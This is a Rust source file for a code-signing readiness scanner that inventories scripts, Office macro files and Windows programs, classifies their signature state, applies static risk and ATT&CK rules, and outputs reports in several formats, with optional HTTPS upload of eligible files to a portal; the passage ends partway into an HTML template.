//! Backlog folder scanner and signing-readiness reporter (`brig scan`).
//!
//! Recursively inventories PowerShell scripts, Office macro-enabled files, and
//! Windows programs/installers without following symlinks. Classifies signature
//! state (unsigned, legacy Office V1/V2 needing V3 upgrade, signed V3, or signed
//! Authenticode) and runs Brigalow's offline static risk rules + MITRE ATT&CK
//! mappings. Optional `--submit` queues eligible unsigned/legacy non-High files
//! to Brigalow's portal upload API; it never approves or overrides any decision.
use brigalow_core::{
    attack,
    intake::{self, Finding, Kind, Severity},
    macros, scripts,
};
use brigalow_crypto::{
    authenticode,
    office::{self, SignatureStatus as OfficeSig},
    program::{self, ProgramError},
};
use sha2::{Digest, Sha256};
use std::{
    ffi::OsString,
    fmt::Write as _,
    fs,
    io::{Read, Write},
    path::{Path, PathBuf},
    time::Duration,
};
use uuid::Uuid;

const DEFAULT_MAX_FILES: usize = 10_000;
const HARD_MAX_FILES: usize = 100_000;
const MAX_DEPTH: usize = 64;

const SCAN_USAGE: &str = "\
usage:
  brig scan [--format table|json|csv|sarif|html] [--output <file>] [--max-files <N>]
            [--submit --server <https://origin> --org <uuid> --project <uuid> [--ca-file <pem>] [--reference <ticket>] [--origin <source>]]
            [--] <directory-or-file>";

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum OutputFormat {
    Table,
    Json,
    Csv,
    Sarif,
    Html,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum SigState {
    Unsigned,
    LegacyV1V2,
    SignedV3,
    SignedV3WithLegacy,
    SignedAuthenticode,
    Unreadable,
}

impl SigState {
    fn code(&self) -> &'static str {
        match self {
            Self::Unsigned => "unsigned",
            Self::LegacyV1V2 => "legacy_v1_v2",
            Self::SignedV3 => "signed_v3",
            Self::SignedV3WithLegacy => "signed_v3_with_legacy",
            Self::SignedAuthenticode => "signed_authenticode",
            Self::Unreadable => "unreadable",
        }
    }
    fn label(&self) -> &'static str {
        match self {
            Self::Unsigned => "Unsigned",
            Self::LegacyV1V2 => "Legacy V1/V2 (upgrade to V3)",
            Self::SignedV3 => "Signed (Office V3)",
            Self::SignedV3WithLegacy => "Signed V3 (+ legacy part)",
            Self::SignedAuthenticode => "Signed (Authenticode)",
            Self::Unreadable => "Unreadable",
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ActionNeeded {
    Ready,
    Sign,
    UpgradeToV3,
    Review,
    Block,
    FixBeforeSigning,
}

impl ActionNeeded {
    fn code(self) -> &'static str {
        match self {
            Self::Ready => "ready",
            Self::Sign => "sign",
            Self::UpgradeToV3 => "upgrade_v3",
            Self::Review => "review",
            Self::Block => "block",
            Self::FixBeforeSigning => "fix_before_signing",
        }
    }
    fn label(self) -> &'static str {
        match self {
            Self::Ready => "Ready",
            Self::Sign => "Queue for signing",
            Self::UpgradeToV3 => "Upgrade to V3 signature",
            Self::Review => "Human review required",
            Self::Block => "Blocked (High risk)",
            Self::FixBeforeSigning => "Fix file before signing",
        }
    }
}

#[derive(Debug, Clone)]
pub struct ScannedFile {
    pub path: String,
    pub full_path: PathBuf,
    pub kind: &'static str,
    pub size: u64,
    pub sha256: String,
    pub signature: SigState,
    pub signer: Option<String>,
    pub severity: Severity,
    pub action: ActionNeeded,
    pub findings: Vec<Finding>,
    pub techniques: Vec<&'static str>,
    pub error: Option<String>,
    pub submission: Option<String>,
}

impl ScannedFile {
    /// True if this file is eligible to be queued to Brigalow's portal upload API.
    /// High-risk files, unreadable files, and already-V3/Authenticode signed files are never queued.
    pub fn submittable(&self) -> bool {
        matches!(self.signature, SigState::Unsigned | SigState::LegacyV1V2)
            && self.severity < Severity::High
            && self.error.is_none()
    }
}

#[derive(Debug, Default)]
pub struct ScanSummary {
    pub total: usize,
    pub scripts: usize,
    pub macros: usize,
    pub programs: usize,
    pub ready: usize,
    pub unsigned: usize,
    pub legacy_v1_v2: usize,
    pub review: usize,
    pub blocked: usize,
    pub unreadable: usize,
    pub skipped_symlinks: usize,
    pub truncated: bool,
}

#[derive(Debug)]
pub struct ScanReport {
    pub target: String,
    pub summary: ScanSummary,
    pub files: Vec<ScannedFile>,
}

struct SubmitConfig {
    server: String,
    org: Uuid,
    project: Uuid,
    ca_file: Option<PathBuf>,
    reference: Option<String>,
    origin: Option<String>,
}

struct ScanArgs {
    target: PathBuf,
    format: OutputFormat,
    output: Option<PathBuf>,
    max_files: usize,
    submit: Option<SubmitConfig>,
}

fn parse_args(args: &[OsString]) -> Result<ScanArgs, String> {
    let mut format = OutputFormat::Table;
    let mut output = None;
    let mut max_files = DEFAULT_MAX_FILES;
    let mut want_submit = false;
    let mut server: Option<String> = None;
    let mut org: Option<Uuid> = None;
    let mut project: Option<Uuid> = None;
    let mut ca_file: Option<PathBuf> = None;
    let mut reference: Option<String> = None;
    let mut origin: Option<String> = None;
    let mut target: Option<PathBuf> = None;

    let mut i = 0;
    let mut flags_done = false;
    while i < args.len() {
        let raw = args[i].to_str().ok_or("arguments must be UTF-8")?;
        if !flags_done && raw == "--" {
            flags_done = true;
            i += 1;
            continue;
        }
        if !flags_done && raw == "--submit" {
            want_submit = true;
            i += 1;
            continue;
        }
        if !flags_done && raw.starts_with("--") {
            let next = args
                .get(i + 1)
                .and_then(|v| v.to_str())
                .ok_or_else(|| SCAN_USAGE.to_string())?;
            match raw {
                "--format" => {
                    format = match next {
                        "table" => OutputFormat::Table,
                        "json" => OutputFormat::Json,
                        "csv" => OutputFormat::Csv,
                        "sarif" => OutputFormat::Sarif,
                        "html" => OutputFormat::Html,
                        _ => return Err("format must be table, json, csv, sarif, or html".into()),
                    };
                }
                "--output" if output.is_none() => output = Some(PathBuf::from(next)),
                "--max-files" => {
                    let parsed: usize = next
                        .parse()
                        .map_err(|_| "max-files must be a positive integer")?;
                    if parsed == 0 || parsed > HARD_MAX_FILES {
                        return Err(format!("max-files must be between 1 and {HARD_MAX_FILES}"));
                    }
                    max_files = parsed;
                }
                "--server" if server.is_none() => server = Some(next.to_string()),
                "--org" if org.is_none() => {
                    let id = Uuid::parse_str(next).map_err(|_| "org must be a UUID")?;
                    if id.is_nil() {
                        return Err("org must not be nil".into());
                    }
                    org = Some(id);
                }
                "--project" if project.is_none() => {
                    let id = Uuid::parse_str(next).map_err(|_| "project must be a UUID")?;
                    if id.is_nil() {
                        return Err("project must not be nil".into());
                    }
                    project = Some(id);
                }
                "--ca-file" if ca_file.is_none() => ca_file = Some(PathBuf::from(next)),
                "--reference" if reference.is_none() => reference = Some(next.to_string()),
                "--origin" if origin.is_none() => origin = Some(next.to_string()),
                _ => return Err(SCAN_USAGE.to_string()),
            }
            i += 2;
        } else {
            if target.replace(PathBuf::from(raw)).is_some() {
                return Err(SCAN_USAGE.to_string());
            }
            i += 1;
        }
    }

    let target = target.ok_or_else(|| SCAN_USAGE.to_string())?;
    let submit = if want_submit {
        let server = server.ok_or("--submit requires --server <https://origin>")?;
        let url = reqwest::Url::parse(&server).map_err(|_| "invalid --server URL")?;
        if url.scheme() != "https"
            || url.host_str().is_none()
            || !url.username().is_empty()
            || url.password().is_some()
            || url.query().is_some()
            || url.fragment().is_some()
            || url.path() != "/"
        {
            return Err("--server must be an https:// origin without path or credentials".into());
        }
        Some(SubmitConfig {
            server: server.trim_end_matches('/').to_string(),
            org: org.ok_or("--submit requires --org <uuid>")?,
            project: project.ok_or("--submit requires --project <uuid>")?,
            ca_file,
            reference,
            origin,
        })
    } else {
        if server.is_some()
            || org.is_some()
            || project.is_some()
            || ca_file.is_some()
            || reference.is_some()
            || origin.is_some()
        {
            return Err("portal options require --submit".into());
        }
        None
    };

    Ok(ScanArgs {
        target,
        format,
        output,
        max_files,
        submit,
    })
}

fn collect_files(
    root: &Path,
    current: &Path,
    depth: usize,
    max_files: usize,
    out: &mut Vec<(String, PathBuf)>,
    skipped_symlinks: &mut usize,
    truncated: &mut bool,
) -> Result<(), String> {
    if depth > MAX_DEPTH {
        return Ok(());
    }
    let meta = fs::symlink_metadata(current)
        .map_err(|e| format!("cannot inspect {}: {e}", current.display()))?;
    if meta.file_type().is_symlink() {
        *skipped_symlinks += 1;
        return Ok(());
    }
    if meta.is_file() {
        let Some(name) = current.file_name().and_then(|n| n.to_str()) else {
            return Ok(());
        };
        if intake::file_type(name).is_some() {
            if out.len() >= max_files {
                *truncated = true;
                return Ok(());
            }
            let rel = current
                .strip_prefix(root)
                .ok()
                .filter(|p| !p.as_os_str().is_empty())
                .unwrap_or_else(|| Path::new(name));
            let display = rel.to_string_lossy().replace('\\', "/");
            out.push((display, current.to_path_buf()));
        }
        return Ok(());
    }
    if !meta.is_dir() {
        return Ok(());
    }
    let mut entries: Vec<PathBuf> = fs::read_dir(current)
        .map_err(|e| format!("cannot read directory {}: {e}", current.display()))?
        .filter_map(|entry| entry.ok().map(|e| e.path()))
        .collect();
    entries.sort();
    for entry in entries {
        if *truncated {
            break;
        }
        collect_files(
            root,
            &entry,
            depth + 1,
            max_files,
            out,
            skipped_symlinks,
            truncated,
        )?;
    }
    Ok(())
}

fn read_bounded(path: &Path, max_bytes: usize) -> Result<Vec<u8>, String> {
    let meta = fs::symlink_metadata(path).map_err(|_| "cannot inspect file".to_string())?;
    if meta.file_type().is_symlink() {
        return Err("symlinks are skipped".into());
    }
    let limit = u64::try_from(max_bytes).unwrap_or(u64::MAX);
    if meta.len() > limit {
        return Err(format!(
            "file exceeds Brigalow limit ({} MB max)",
            max_bytes / 1_048_576
        ));
    }
    let file = fs::File::open(path).map_err(|_| "cannot open file".to_string())?;
    let mut bytes = Vec::with_capacity(usize::try_from(meta.len()).unwrap_or(0));
    file.take(limit.saturating_add(1))
        .read_to_end(&mut bytes)
        .map_err(|_| "cannot read file".to_string())?;
    if bytes.len() > max_bytes {
        return Err(format!(
            "file exceeds Brigalow limit ({} MB max)",
            max_bytes / 1_048_576
        ));
    }
    Ok(bytes)
}

fn sha256_hex(bytes: &[u8]) -> String {
    Sha256::digest(bytes)
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect()
}

fn highest_severity(findings: &[Finding]) -> Severity {
    findings
        .iter()
        .map(|f| f.severity)
        .max()
        .unwrap_or(Severity::Info)
}

fn scan_one(rel: String, path: PathBuf) -> ScannedFile {
    let name = path
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or(&rel)
        .to_string();
    let kind = intake::kind(&name);
    let kind_label = match kind {
        Kind::Script => "script",
        Kind::Macros => "office",
        Kind::Program => "program",
    };
    let max_bytes = intake::most_bytes(&name);
    let bytes = match read_bounded(&path, max_bytes) {
        Ok(b) => b,
        Err(err) => {
            let size = fs::symlink_metadata(&path).map(|m| m.len()).unwrap_or(0);
            return ScannedFile {
                path: rel,
                full_path: path,
                kind: kind_label,
                size,
                sha256: String::new(),
                signature: SigState::Unreadable,
                signer: None,
                severity: Severity::Info,
                action: ActionNeeded::FixBeforeSigning,
                findings: vec![],
                techniques: vec![],
                error: Some(err),
                submission: None,
            };
        }
    };
    let size = bytes.len() as u64;
    let sha256 = sha256_hex(&bytes);

    match kind {
        Kind::Script => match authenticode::inspect_script(&bytes) {
            Ok(inspected) => {
                let findings = scripts::review(&inspected.source);
                let severity = highest_severity(&findings);
                let techniques = attack::all(&findings);
                let signature = if inspected.signed {
                    SigState::SignedAuthenticode
                } else {
                    SigState::Unsigned
                };
                let action = if severity == Severity::High {
                    ActionNeeded::Block
                } else if inspected.signed {
                    if severity == Severity::Medium {
                        ActionNeeded::Review
                    } else {
                        ActionNeeded::Ready
                    }
                } else if severity == Severity::Medium {
                    ActionNeeded::Review
                } else {
                    ActionNeeded::Sign
                };
                ScannedFile {
                    path: rel,
                    full_path: path,
                    kind: kind_label,
                    size,
                    sha256,
                    signature,
                    signer: inspected.signer,
                    severity,
                    action,
                    findings,
                    techniques,
                    error: None,
                    submission: None,
                }
            }
            Err(err) => ScannedFile {
                path: rel,
                full_path: path,
                kind: kind_label,
                size,
                sha256,
                signature: SigState::Unreadable,
                signer: None,
                severity: Severity::Info,
                action: ActionNeeded::FixBeforeSigning,
                findings: vec![],
                techniques: vec![],
                error: Some(err.to_string()),
                submission: None,
            },
        },
        Kind::Macros => match office::inspect_with_status(&name, &bytes) {
            Ok((status, listing)) => {
                let mut findings = listing.findings;
                findings.extend(macros::review(&listing.text));
                findings
                    .sort_by_key(|f| (std::cmp::Reverse(f.severity), f.line.unwrap_or(u32::MAX)));
                let signature = match status {
                    OfficeSig::Unsigned => SigState::Unsigned,
                    OfficeSig::LegacyV1V2 => SigState::LegacyV1V2,
                    OfficeSig::SignedV3 { has_legacy: true } => SigState::SignedV3WithLegacy,
                    OfficeSig::SignedV3 { has_legacy: false } => SigState::SignedV3,
                };
                if signature == SigState::SignedV3 {
                    findings.retain(|f| f.rule != "macro-signed-before");
                }
                let severity = highest_severity(&findings);
                let techniques = attack::all(&findings);
                let action = if severity == Severity::High {
                    ActionNeeded::Block
                } else {
                    match signature {
                        SigState::SignedV3 => {
                            if severity == Severity::Medium {
                                ActionNeeded::Review
                            } else {
                                ActionNeeded::Ready
                            }
                        }
                        SigState::LegacyV1V2 | SigState::SignedV3WithLegacy => {
                            ActionNeeded::UpgradeToV3
                        }
                        _ => ActionNeeded::Review,
                    }
                };
                ScannedFile {
                    path: rel,
                    full_path: path,
                    kind: kind_label,
                    size,
                    sha256,
                    signature,
                    signer: None,
                    severity,
                    action,
                    findings,
                    techniques,
                    error: None,
                    submission: None,
                }
            }
            Err(err) => ScannedFile {
                path: rel,
                full_path: path,
                kind: kind_label,
                size,
                sha256,
                signature: SigState::Unreadable,
                signer: None,
                severity: Severity::Info,
                action: ActionNeeded::FixBeforeSigning,
                findings: vec![],
                techniques: vec![],
                error: Some(err.to_string()),
                submission: None,
            },
        },
        Kind::Program => match program::inspect(&name, &bytes) {
            Ok(listing) => {
                let findings = listing.findings;
                let severity = highest_severity(&findings);
                let techniques = attack::all(&findings);
                let action = if severity == Severity::High {
                    ActionNeeded::Block
                } else {
                    ActionNeeded::Review
                };
                ScannedFile {
                    path: rel,
                    full_path: path,
                    kind: kind_label,
                    size,
                    sha256,
                    signature: SigState::Unsigned,
                    signer: None,
                    severity,
                    action,
                    findings,
                    techniques,
                    error: None,
                    submission: None,
                }
            }
            Err(ProgramError::AlreadySigned(signer)) => ScannedFile {
                path: rel,
                full_path: path,
                kind: kind_label,
                size,
                sha256,
                signature: SigState::SignedAuthenticode,
                signer: Some(signer),
                severity: Severity::Info,
                action: ActionNeeded::Ready,
                findings: vec![],
                techniques: vec![],
                error: None,
                submission: None,
            },
            Err(err) => ScannedFile {
                path: rel,
                full_path: path,
                kind: kind_label,
                size,
                sha256,
                signature: SigState::Unreadable,
                signer: None,
                severity: Severity::Info,
                action: ActionNeeded::FixBeforeSigning,
                findings: vec![],
                techniques: vec![],
                error: Some(err.to_string()),
                submission: None,
            },
        },
    }
}

pub fn scan_path(target: &Path, max_files: usize) -> Result<ScanReport, String> {
    let mut discovered = Vec::new();
    let mut skipped_symlinks = 0usize;
    let mut truncated = false;
    collect_files(
        target,
        target,
        0,
        max_files,
        &mut discovered,
        &mut skipped_symlinks,
        &mut truncated,
    )?;

    let mut summary = ScanSummary {
        skipped_symlinks,
        truncated,
        ..Default::default()
    };
    let mut files = Vec::with_capacity(discovered.len());
    for (rel, full) in discovered {
        let item = scan_one(rel, full);
        summary.total += 1;
        match item.kind {
            "script" => summary.scripts += 1,
            "office" => summary.macros += 1,
            "program" => summary.programs += 1,
            _ => {}
        }
        match item.signature {
            SigState::Unsigned => summary.unsigned += 1,
            SigState::LegacyV1V2 | SigState::SignedV3WithLegacy => summary.legacy_v1_v2 += 1,
            SigState::Unreadable => summary.unreadable += 1,
            SigState::SignedV3 | SigState::SignedAuthenticode => {}
        }
        match item.action {
            ActionNeeded::Ready => summary.ready += 1,
            ActionNeeded::Review => summary.review += 1,
            ActionNeeded::Block => summary.blocked += 1,
            ActionNeeded::Sign | ActionNeeded::UpgradeToV3 | ActionNeeded::FixBeforeSigning => {}
        }
        files.push(item);
    }

    Ok(ScanReport {
        target: target.display().to_string(),
        summary,
        files,
    })
}

fn percent_encode_query(value: &str) -> String {
    let mut out = String::with_capacity(value.len());
    for byte in value.bytes() {
        if byte.is_ascii_alphanumeric() || matches!(byte, b'-' | b'_' | b'.' | b'~') {
            out.push(byte as char);
        } else {
            let _ = write!(out, "%{byte:02X}");
        }
    }
    out
}

async fn submit_eligible(report: &mut ScanReport, cfg: &SubmitConfig) -> Result<(), String> {
    let token = std::env::var("BRIGALOW_TOKEN")
        .ok()
        .filter(|t| !t.trim().is_empty())
        .ok_or("BRIGALOW_TOKEN environment variable required for --submit")?;
    let mut builder = reqwest::Client::builder()
        .https_only(true)
        .no_proxy()
        .redirect(reqwest::redirect::Policy::none())
        .timeout(Duration::from_secs(60));
    if let Some(ca_path) = &cfg.ca_file {
        let pem = fs::read(ca_path).map_err(|_| "cannot read --ca-file")?;
        let certs = reqwest::Certificate::from_pem_bundle(&pem)
            .map_err(|_| "invalid PEM certificate in --ca-file")?;
        if certs.is_empty() {
            return Err("no certificates found in --ca-file".into());
        }
        for cert in certs {
            builder = builder.add_root_certificate(cert);
        }
    }
    let client = builder.build().map_err(|_| "cannot build HTTPS client")?;

    for file in &mut report.files {
        if !file.submittable() {
            file.submission = Some(if file.severity == Severity::High {
                "skipped (high risk — blocked)".into()
            } else if file.error.is_some() {
                "skipped (unreadable)".into()
            } else {
                "skipped (already signed)".into()
            });
            continue;
        }
        let Some(name) = file.full_path.file_name().and_then(|n| n.to_str()) else {
            file.submission = Some("skipped (invalid filename)".into());
            continue;
        };
        if !intake::valid_name(name) {
            file.submission = Some("skipped (filename not allowed by portal)".into());
            continue;
        }
        if file.kind == "program" && cfg.origin.as_deref().is_none_or(|o| o.trim().is_empty()) {
            file.submission = Some("skipped (programs require --origin)".into());
            continue;
        }
        let max_bytes = intake::most_bytes(name);
        let bytes = match read_bounded(&file.full_path, max_bytes) {
            Ok(b) => b,
            Err(err) => {
                file.submission = Some(format!("error ({err})"));
                continue;
            }
        };
        let mut url = format!(
            "{}/v1/orgs/{}/projects/{}/scripts?name={}",
            cfg.server,
            cfg.org,
            cfg.project,
            percent_encode_query(name)
        );
        if let Some(reference) = &cfg.reference {
            let _ = write!(url, "&reference={}", percent_encode_query(reference));
        }
        if file.kind == "program" {
            if let Some(origin) = &cfg.origin {
                let _ = write!(url, "&origin={}", percent_encode_query(origin));
            }
        }
        match client
            .post(&url)
            .bearer_auth(&token)
            .header("content-type", "application/octet-stream")
            .body(bytes)
            .send()
            .await
        {
            Ok(resp) if resp.status().is_success() => {
                let id = resp
                    .json::<serde_json::Value>()
                    .await
                    .ok()
                    .and_then(|v| v["id"].as_str().map(str::to_string))
                    .unwrap_or_else(|| "queued".into());
                file.submission = Some(format!("queued ({id})"));
            }
            Ok(resp) => {
                file.submission = Some(format!("rejected (HTTP {})", resp.status().as_u16()));
            }
            Err(_) => {
                file.submission = Some("error (network failure)".into());
            }
        }
    }
    Ok(())
}

pub fn render_table(report: &ScanReport) -> String {
    let s = &report.summary;
    let mut out = String::new();
    let _ = writeln!(out, "Brigalow Signing Readiness & Backlog Scan");
    let _ = writeln!(out, "Target: {}", report.target);
    let _ = writeln!(
        out,
        "Files: {} total ({} scripts, {} Office macros, {} programs/installers)",
        s.total, s.scripts, s.macros, s.programs
    );
    let _ = writeln!(
        out,
        "Posture: {} ready · {} unsigned · {} legacy V1/V2 (upgrade to V3) · {} human review · {} blocked (High) · {} unreadable",
        s.ready, s.unsigned, s.legacy_v1_v2, s.review, s.blocked, s.unreadable
    );
    if s.skipped_symlinks > 0 {
        let _ = writeln!(out, "Skipped symlinks: {}", s.skipped_symlinks);
    }
    if s.truncated {
        let _ = writeln!(
            out,
            "Warning: file limit reached; increase --max-files to scan more."
        );
    }
    let _ = writeln!(out);
    if report.files.is_empty() {
        let _ = writeln!(
            out,
            "No supported scripts, Office macro files, or Windows programs found."
        );
        return out;
    }
    let _ = writeln!(
        out,
        "{:<36}  {:<8}  {:<28}  {:<7}  {:<24}  ATT&CK",
        "PATH", "TYPE", "SIGNATURE", "RISK", "ACTION"
    );
    let _ = writeln!(out, "{}", "-".repeat(120));
    for f in &report.files {
        let sig_text = match &f.signer {
            Some(signer) => format!("{} ({signer})", f.signature.label()),
            None => f.signature.label().to_string(),
        };
        let tech = if f.techniques.is_empty() {
            "-".to_string()
        } else {
            f.techniques.join(", ")
        };
        let _ = writeln!(
            out,
            "{:<36}  {:<8}  {:<28}  {:<7}  {:<24}  {}",
            truncate_cell(&f.path, 36),
            f.kind,
            truncate_cell(&sig_text, 28),
            f.severity.as_str(),
            truncate_cell(f.action.label(), 24),
            tech
        );
        if let Some(err) = &f.error {
            let _ = writeln!(out, "    ! {err}");
        }
        for finding in f.findings.iter().take(3) {
            let line = finding
                .line
                .map(|l| format!(" (line {l})"))
                .unwrap_or_default();
            let _ = writeln!(
                out,
                "    - [{}] {}: {}{}",
                finding.severity.as_str(),
                finding.rule,
                finding.detail,
                line
            );
        }
        if f.findings.len() > 3 {
            let _ = writeln!(out, "    - ... and {} more findings", f.findings.len() - 3);
        }
        if let Some(sub) = &f.submission {
            let _ = writeln!(out, "    -> portal: {sub}");
        }
    }
    let _ = writeln!(out);
    let _ = writeln!(
        out,
        "Note: Offline static triage only (not a compliance certification or sandbox verdict)."
    );
    out
}

fn truncate_cell(s: &str, max: usize) -> String {
    let count = s.chars().count();
    if count <= max {
        s.to_string()
    } else if max > 1 {
        let head: String = s.chars().take(max - 1).collect();
        format!("{head}\u{2026}")
    } else {
        s.chars().take(max).collect()
    }
}

pub fn render_json(report: &ScanReport) -> String {
    let files: Vec<serde_json::Value> = report
        .files
        .iter()
        .map(|f| {
            serde_json::json!({
                "path": f.path,
                "kind": f.kind,
                "size": f.size,
                "sha256": f.sha256,
                "signature": f.signature.code(),
                "signature_label": f.signature.label(),
                "signer": f.signer,
                "severity": f.severity.as_str(),
                "action": f.action.code(),
                "action_label": f.action.label(),
                "submittable": f.submittable(),
                "attack_techniques": f.techniques,
                "findings": f.findings,
                "error": f.error,
                "submission": f.submission,
            })
        })
        .collect();
    let payload = serde_json::json!({
        "version": 1,
        "tool": "brig scan",
        "disclaimer": "Offline static inventory only; not a compliance certification or dynamic sandbox verdict.",
        "target": report.target,
        "summary": {
            "total": report.summary.total,
            "scripts": report.summary.scripts,
            "macros": report.summary.macros,
            "programs": report.summary.programs,
            "ready": report.summary.ready,
            "unsigned": report.summary.unsigned,
            "legacy_v1_v2": report.summary.legacy_v1_v2,
            "review": report.summary.review,
            "blocked": report.summary.blocked,
            "unreadable": report.summary.unreadable,
            "skipped_symlinks": report.summary.skipped_symlinks,
            "truncated": report.summary.truncated,
        },
        "files": files,
    });
    serde_json::to_string_pretty(&payload).unwrap_or_else(|_| "{}".into()) + "\n"
}

fn csv_cell(raw: &str) -> String {
    let cleaned = raw.replace(['\r', '\n'], " ");
    // Neutralize Excel/Calc formula injection (matches brigalow-server/src/log.rs).
    let safe = if cleaned.starts_with(['=', '+', '-', '@', '\t']) {
        format!("'{cleaned}")
    } else {
        cleaned
    };
    if safe.contains([',', '"']) {
        format!("\"{}\"", safe.replace('"', "\"\""))
    } else {
        safe
    }
}

pub fn render_csv(report: &ScanReport) -> String {
    let mut out = String::from(
        "path,kind,size,sha256,signature,signer,risk,action,attack_techniques,findings_count,top_finding,error,submission\n",
    );
    for f in &report.files {
        let top = f
            .findings
            .first()
            .map(|x| format!("{}: {}", x.rule, x.detail))
            .unwrap_or_default();
        let row = [
            csv_cell(&f.path),
            csv_cell(f.kind),
            f.size.to_string(),
            csv_cell(&f.sha256),
            csv_cell(f.signature.label()),
            csv_cell(f.signer.as_deref().unwrap_or("")),
            csv_cell(f.severity.as_str()),
            csv_cell(f.action.label()),
            csv_cell(&f.techniques.join(" ")),
            f.findings.len().to_string(),
            csv_cell(&top),
            csv_cell(f.error.as_deref().unwrap_or("")),
            csv_cell(f.submission.as_deref().unwrap_or("")),
        ];
        out.push_str(&row.join(","));
        out.push('\n');
    }
    out
}

pub fn render_sarif(report: &ScanReport) -> String {
    let mut results = Vec::new();
    for f in &report.files {
        if matches!(f.signature, SigState::Unsigned) {
            results.push(serde_json::json!({
                "ruleId": "brigalow/unsigned-artifact",
                "level": "warning",
                "message": {
                    "text": format!("{} ({}) is unsigned and needs signing before App Control / trusted publisher enforcement.", f.path, f.kind)
                },
                "locations": [{
                    "physicalLocation": {
                        "artifactLocation": { "uri": f.path }
                    }
                }]
            }));
        } else if matches!(
            f.signature,
            SigState::LegacyV1V2 | SigState::SignedV3WithLegacy
        ) {
            results.push(serde_json::json!({
                "ruleId": "brigalow/legacy-office-v1-v2-signature",
                "level": "warning",
                "message": {
                    "text": format!("{} uses a legacy Office V1/V2 VBA signature; re-sign with Office V3.", f.path)
                },
                "locations": [{
                    "physicalLocation": {
                        "artifactLocation": { "uri": f.path }
                    }
                }]
            }));
        }
        for finding in &f.findings {
            let level = match finding.severity {
                Severity::High => "error",
                Severity::Medium => "warning",
                Severity::Low | Severity::Info => "note",
            };
            let mut physical = serde_json::json!({
                "artifactLocation": { "uri": f.path }
            });
            if let Some(line) = finding.line {
                physical["region"] = serde_json::json!({ "startLine": line });
            }
            let tags = attack::techniques(finding);
            results.push(serde_json::json!({
                "ruleId": format!("brigalow/{}", finding.rule),
                "level": level,
                "message": { "text": finding.detail },
                "locations": [{ "physicalLocation": physical }],
                "properties": { "attack": tags }
            }));
        }
    }
    let sarif = serde_json::json!({
        "$schema": "https://json.schemastore.org/sarif-2.1.0.json",
        "version": "2.1.0",
        "runs": [{
            "tool": {
                "driver": {
                    "name": "Brigalow",
                    "version": env!("CARGO_PKG_VERSION"),
                    "informationUri": "https://github.com/yumaitau/brigalow"
                }
            },
            "results": results
        }]
    });
    serde_json::to_string_pretty(&sarif).unwrap_or_else(|_| "{}".into()) + "\n"
}

fn escape_html(raw: &str) -> String {
    let mut out = String::with_capacity(raw.len());
    for c in raw.chars() {
        match c {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            '"' => out.push_str("&quot;"),
            '\'' => out.push_str("&#39;"),
            _ => out.push(c),
        }
    }
    out
}

pub fn render_html(report: &ScanReport) -> String {
    let s = &report.summary;
    let total = s.total.max(1) as f64;
    let pct = |n: usize| n as f64 / total * 100.0;
    // Mutually exclusive posture segments that sum to exactly s.total (100%):
    let seg_ready = report
        .files
        .iter()
        .filter(|f| f.action == ActionNeeded::Ready)
        .count();
    let seg_upgrade = report
        .files
        .iter()
        .filter(|f| f.action == ActionNeeded::UpgradeToV3)
        .count();
    let seg_blocked_err = report
        .files
        .iter()
        .filter(|f| {
            matches!(
                f.action,
                ActionNeeded::Block | ActionNeeded::FixBeforeSigning
            )
        })
        .count();
    let seg_needs_work = s
        .total
        .saturating_sub(seg_ready + seg_upgrade + seg_blocked_err);
    let pct_ready_int = (seg_ready as f64 / total * 100.0).round() as usize;

    let mut rows = String::new();
    for f in &report.files {
        let risk_cls = match f.severity {
            Severity::Info => "ok",
            Severity::Low => "muted",
            Severity::Medium => "warn",
            Severity::High => "bad",
        };
        let sig_cls = match f.signature {
            SigState::SignedV3 | SigState::SignedAuthenticode => "ok",
            SigState::LegacyV1V2 | SigState::SignedV3WithLegacy => "warn",
            SigState::Unsigned => "muted",
            SigState::Unreadable => "bad",
        };
        let action_cls = match f.action {
            ActionNeeded::Ready => "ok",
            ActionNeeded::Sign | ActionNeeded::UpgradeToV3 | ActionNeeded::Review => "warn",
            ActionNeeded::Block | ActionNeeded::FixBeforeSigning => "bad",
        };
        let mut details = String::new();
        if let Some(signer) = &f.signer {
            let _ = write!(
                details,
                "<div class=\"meta\">Publisher CN: <code>{}</code></div>",
                escape_html(signer)
            );
        }
        if let Some(err) = &f.error {
            let _ = write!(details, "<div class=\"err\">{}</div>", escape_html(err));
        }
        if !f.findings.is_empty() {
            details.push_str("<ul class=\"findings\">");
            for item in f.findings.iter().take(4) {
                let line = item
                    .line
                    .map(|l| format!(" <span class=\"ln\">L{l}</span>"))
                    .unwrap_or_default();
                let _ = write!(
                    details,
                    "<li><code>{}</code>{} — {}</li>",
                    escape_html(&item.rule),
                    line,
                    escape_html(&item.detail)
                );
            }
            if f.findings.len() > 4 {
                let _ = write!(
                    details,
                    "<li class=\"more\">+ {} more findings</li>",
                    f.findings.len() - 4
                );
            }
            details.push_str("</ul>");
        }
        if let Some(sub) = &f.submission {
            let _ = write!(
                details,
                "<div class=\"meta\">Portal: <code>{}</code></div>",
                escape_html(sub)
            );
        }
        let tech_html = if f.techniques.is_empty() {
            "<span class=\"dim\">—</span>".to_string()
        } else {
            f.techniques
                .iter()
                .map(|t| format!("<span class=\"pill\">{}</span>", escape_html(t)))
                .collect::<Vec<_>>()
                .join(" ")
        };
        let short_hash = f.sha256.get(..12).unwrap_or("");
        let _ = write!(
            rows,
            "<tr>\
               <td><div class=\"path\">{}</div><div class=\"hash\">{} · {} B</div></td>\
               <td><span class=\"kind\">{}</span></td>\
               <td><span class=\"badge {sig_cls}\">{}</span></td>\
               <td><span class=\"badge {risk_cls}\">{}</span></td>\
               <td><span class=\"badge {action_cls}\">{}</span></td>\
               <td>{tech_html}</td>\
               <td>{details}</td>\
             </tr>",
            escape_html(&f.path),
            escape_html(short_hash),
            f.size,
            escape_html(f.kind),
            escape_html(f.signature.label()),
            escape_html(f.severity.as_str()),
            escape_html(f.action.label()),
        );
    }

    format!(
        r#"<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Brigalow Signing Readiness &amp; Backlog Report</title>
<style>
:root {{
  --canvas: oklch(0.97 0.005 267);
  --surface: oklch(0.997 0.001 267);
